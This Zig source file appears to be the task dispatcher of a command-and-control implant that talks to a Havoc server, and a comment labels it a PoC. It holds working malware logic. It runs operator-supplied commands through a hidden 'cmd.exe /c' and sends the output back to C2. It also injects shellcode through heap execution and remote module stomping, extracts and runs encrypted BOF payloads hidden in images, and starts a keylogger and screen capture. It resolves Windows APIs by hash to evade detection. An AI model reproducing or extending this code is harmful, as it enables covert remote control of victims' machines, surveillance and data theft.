const std = @import("std");
const common = @import("../common.zig");
const defs = @import("../definitions/definitions.zig");
const resolver = @import("../resolver.zig");
const processes = @import("processes.zig");
const spy = @import("spy.zig");
const injector = @import("injector.zig");
const coff_loader = @import("coff_loader.zig");
const crypto = @import("../storage/crypto.zig");
const stegano = @import("../storage/stegano.zig");
const havoc = @import("../network/havoc.zig");
const dbg = common.dbg;

pub const TaskId = enum(u8) {
    // Agent Control (0x01 - 0x0F)
    SYS_SLEEP = 0x01,
    SYS_DIE = 0x02,
    SYS_INFO = 0x03,

    // Process (0x10 - 0x1F)
    PROC_LIST = 0x10,
    PROC_KILL = 0x11,
    PROC_SPAWN = 0x12,

    // File System (0x20 - 0x2F)
    FS_LS = 0x20,
    FS_DOWNLOAD = 0x21,
    FS_UPLOAD = 0x22,

    // Injection & Tasking (0x30 - 0x3F)
    INJ_SHELLCODE = 0x30,
    INJ_REMOTE = 0x31,
    INJ_BOF = 0x32,

    // Post-Exploitation (0x40 - 0x4F)
    PEX_SCREENSHOT = 0x40,
    PEX_KEYLOG = 0x41,

    _, // Catch-all cho các task chưa định nghĩa
};

/// Cấu trúc của một gói tin Task nhận được từ C2
/// [1 byte Magic][1 byte Task ID][4 bytes Arg Len][N bytes Args...]
pub const TaskPacket = struct {
    task_id: TaskId,
    args: []const u8,
};

pub fn DispatchTask(allocator: std.mem.Allocator, packet: TaskPacket) void {
    switch (packet.task_id) {
        .INJ_SHELLCODE => dbg("Dispatching Task: INJ_SHELLCODE (Args len: {d})", .{packet.args.len}),
        .INJ_BOF => dbg("Dispatching Task: INJ_BOF (Args len: {d})", .{packet.args.len}),
        .SYS_DIE => dbg("Dispatching Task: SYS_DIE (Args len: {d})", .{packet.args.len}),
        .SYS_INFO => dbg("Dispatching Task: SYS_INFO (Args len: {d})", .{packet.args.len}),
        .PROC_LIST => dbg("Dispatching Task: PROC_LIST (Args len: {d})", .{packet.args.len}),
        .PEX_KEYLOG => dbg("Dispatching Task: PEX_KEYLOG (Args len: {d})", .{packet.args.len}),
        else => dbg("Dispatching Task: UNKNOWN (0x{X}) (Args len: {d})", .{ @intFromEnum(packet.task_id), packet.args.len }),
    }

    switch (packet.task_id) {
        .PROC_LIST => {
            processes.listProcesses(allocator) catch |err| {
                dbg("Process listing failed: {any}", .{err});
            };
        },
        .PROC_SPAWN => {
            dbg("Executing Shell Command (Low-level): {s}", .{packet.args});

            const pCreatePipe: defs.KERNEL32.CREATE_PIPE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_CREATEPIPE) orelse return);
            const pSetHandleInfo: defs.KERNEL32.SET_HANDLE_INFO = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_SETHANDLEINFORMATION) orelse return);
            const pCreateProcessW: defs.KERNEL32.CREATE_PROCESS = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_CREATEPROCESSW) orelse return);
            const pReadFile: defs.KERNEL32.READ_FILE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_READFILE) orelse return);
            const pCloseHandle: defs.KERNEL32.C_HANDLE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_CLOSEHANDLE) orelse return);

            var h_read: ?common.HANDLE = null;
            var h_write: ?common.HANDLE = null;

            if (pCreatePipe(@ptrCast(&h_read), @ptrCast(&h_write), null, 0) == 0) {
                dbg("Failed to create pipe", .{});
                return;
            }
            defer if (h_read) |h| {
                _ = pCloseHandle(h);
            };

            // Ensure the write handle is inherited
            _ = pSetHandleInfo(h_write.?, defs.PROCESS.HANDLE_FLAG_INHERIT, defs.PROCESS.HANDLE_FLAG_INHERIT);

            var si = std.mem.zeroes(defs.PROCESS.STARTUPINFOW);
            si.cb = @sizeOf(defs.PROCESS.STARTUPINFOW);
            si.hStdError = h_write;
            si.hStdOutput = h_write;
            si.dwFlags = defs.PROCESS.STARTF_USESTDHANDLES;

            var pi = std.mem.zeroes(defs.PROCESS.PROCESS_INFORMATION);

            // Format cmd line: "cmd.exe /c " + args
            var cmd_buf: [1024]u16 = undefined;
            const cmd_prefix = std.unicode.utf8ToUtf16LeStringLiteral("cmd.exe /c ");
            std.mem.copyForwards(u16, &cmd_buf, cmd_prefix);
            
            var utf16_args: [512]u16 = undefined;
            const args_len = std.unicode.utf8ToUtf16Le(utf16_args[0..], packet.args) catch 0;
            std.mem.copyForwards(u16, cmd_buf[cmd_prefix.len..], utf16_args[0..args_len]);
            cmd_buf[cmd_prefix.len + args_len] = 0;

            if (pCreateProcessW(null, @ptrCast(&cmd_buf), null, null, true, defs.PROCESS.CREATE_NO_WINDOW, null, null, &si, &pi) == 0) {
                dbg("Failed to create process", .{});
                _ = pCloseHandle(h_write.?);
                return;
            }
            _ = pCloseHandle(pi.hProcess.?);
            _ = pCloseHandle(pi.hThread.?);
            _ = pCloseHandle(h_write.?); // Close write end so ReadFile returns when process exits

            var full_output = std.ArrayList(u8).empty;
            defer full_output.deinit(allocator);

            var buffer: [4096]u8 = undefined;
            var bytes_read: u32 = 0;
            while (pReadFile(h_read.?, &buffer, @sizeOf(@TypeOf(buffer)), &bytes_read, null) != 0 and bytes_read > 0) {
                full_output.appendSlice(allocator, buffer[0..bytes_read]) catch |err| {
                    dbg("Failed to append output: {any}", .{err});
                    break;
                };
            }

            havoc.reportTaskOutput(allocator, @intFromEnum(TaskId.PROC_SPAWN), full_output.items) catch |err| {
                dbg("Failed to report task output: {any}", .{err});
            };
        },
        .PEX_SCREENSHOT => {
            spy.takeScreenshot() catch |err| {
                dbg("Screen capture failed: {any}", .{err});
            };
        },
        .PEX_KEYLOG => {
            dbg("Starting Keylogger Surveillance...", .{});
            // Parse duration from args (simplistic parse)
            var duration: u32 = 30; // Default 30s
            if (packet.args.len > 0) {
                duration = std.fmt.parseInt(u32, packet.args, 10) catch 30;
            }

            spy.startKeylogger(allocator, duration) catch |err| {
                dbg("Keylogger failed: {any}", .{err});
            };
        },
        .INJ_SHELLCODE => {
            // Mặc định dùng Heap execution cho stealth,
            // hoặc chuyển sang Module Stomping nếu được yêu cầu (PoC mặc định dùng Heap)
            injector.executeViaHeap(packet.args);
        },
        .INJ_REMOTE => {
            dbg("Processing Remote Injection (Module Stomping)...", .{});
            // Giả sử 4 byte đầu của args là PID
            if (packet.args.len >= 4) {
                const target_pid = std.mem.readInt(u32, packet.args[0..4], .little);
                const payload = packet.args[4..];
                injector.moduleStomping(target_pid, payload, null) catch |err| {
                    dbg("Module Stomping failed: {any}", .{err});
                };
            } else {
                dbg("Invalid args for Remote Injection.", .{});
            }
        },
        .INJ_BOF => {
            dbg("Processing BOF Payload...", .{});

            // 1. Kiểm tra xem payload có ẩn trong ảnh (Steganography) không
            var bof_encrypted_data: []const u8 = packet.args;
            if (stegano.ExtractFromImage(packet.args)) |extracted| {
                dbg("Extracted BOF payload from steganographic carrier.", .{});
                bof_encrypted_data = extracted;
            } else {
                dbg("Treating payload as direct encrypted BOF.", .{});
            }

            // 2. Giải mã Time-based và kiểm tra Integrity
            if (crypto.decryptBofPayload(allocator, bof_encrypted_data)) |decrypted_bof| {
                defer allocator.free(decrypted_bof);

                // 3. Nạp và thực thi BOF
                coff_loader.LoadAndExecuteBOF(allocator, decrypted_bof) catch |err| {
                    dbg("Failed to load and execute BOF: {any}", .{err});
                };
            } else |err| {
                dbg("Failed to decrypt BOF payload: {any}", .{err});
            }
        },
        .SYS_DIE => {
            dbg("Termination command received. Unloading...", .{});
            const pExitProcess: defs.KERNEL32.EXIT_PROCESS = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.additiveHash("ExitProcess")) orelse return);
            pExitProcess(0);
        },
        .SYS_INFO => {
            // Logic thu thập thông tin và gửi trả lại C2
            dbg("Collecting system info...", .{});
        },
        else => {
            dbg("Task type {X} not implemented yet.", .{@intFromEnum(packet.task_id)});
        },
    }
}
